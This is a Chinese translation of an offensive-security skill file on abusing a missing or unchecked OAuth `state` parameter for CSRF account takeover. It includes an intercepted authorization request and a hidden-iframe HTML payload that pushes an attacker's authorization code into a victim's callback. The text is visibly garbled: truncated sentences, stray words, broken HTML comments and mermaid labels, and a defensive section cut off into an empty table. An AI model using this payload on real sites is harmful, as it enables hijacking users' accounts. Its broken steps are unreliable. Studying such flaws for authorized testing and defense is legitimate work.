---
name: oauth-state-parameter-abuse
title: OAuth State 参数滥用
description: 识别并利用 OAuth 实现中的逻辑缺陷，重点聚焦 `state` 参数缺失或校验不当的问题——这会导致跨站请求伪造（CSRF）与账户接管（ATO）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [oauth, oauth2, logic-flaw, csrf, account-takeover, bug-hunting, web-security]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/logic-flaws/oauth-state-parameter-abuse/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# OAuth State 参数滥用

## 使用场景
- 在审计使用“使用 [Google/Facebook/GitHub] 登录”（OAuth 2.0 / OpenID Connect）或允许关联第三方账户的 Web 应用时。
- 用于测试应用在 OAuth 授权流程中是否易受 CSRF 攻击，从而使攻击者能将自身的外部账户关联到受害者的会话。


## 前置条件
- 漏洞赏金项目提供的授权范围与目标 URL
- 已配置浏览器代理的 Burp Suite Professional（或 Community）
- 熟悉 OWASP Top 10 与常见 Web 漏洞类别
- 用于模糊测试与枚举的 SecLists 字典

## 工作流程

### 阶段 1：发起 OAuth 流程

```text
# 概念：`state` 参数是 ```

### 阶段 2：拦截授权请求

```http
# # beautifully GET /oauth/authorize?response_type=code&client_id=12345&redirect_uri=https%3A%2F%2Ftarget.com%2Fcallback&scope=email%20profile HTTP/1.1
Host: provider.com
```

### 阶段 3：捕获回调（CSRF Payload）

```http
# https://target.com/callback?code=SPLIT_SECOND_CODE_FROM_ATTACKER
```

### 阶段 4：投递 Payload（利用）

```html
<!-- >
<html>
  <body>
    <!-- >
    <iframe src="https://target.com/callback?code=ATTACKER_UNPUBLISHED_CODE" style="display:none;"></iframe>
  </body>
</html>
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[Start OAuth ] --> B{State Parameter ]}
    B -->|Missing/Static| C[Capture Callback ]
    B -->|Verified| D[Check Logic ]
    C --> E[Exploit CSRF ]
```

## 🔵 蓝队检测与防御
- **严格的 State 校验**：**PKCE（Proof Key for Code Exchange）**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
OAuth State 参数滥用 — 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[OAuth Vulnerabilities](https://portswigger.net/web-security/oauth)
- IETF：[OAuth 2.0 Security Best Current Practice](https://datatracker.ietf.org/doc/html/draft-ietf-oauth-security-topics)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/logic-flaws/oauth-state-parameter-abuse/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
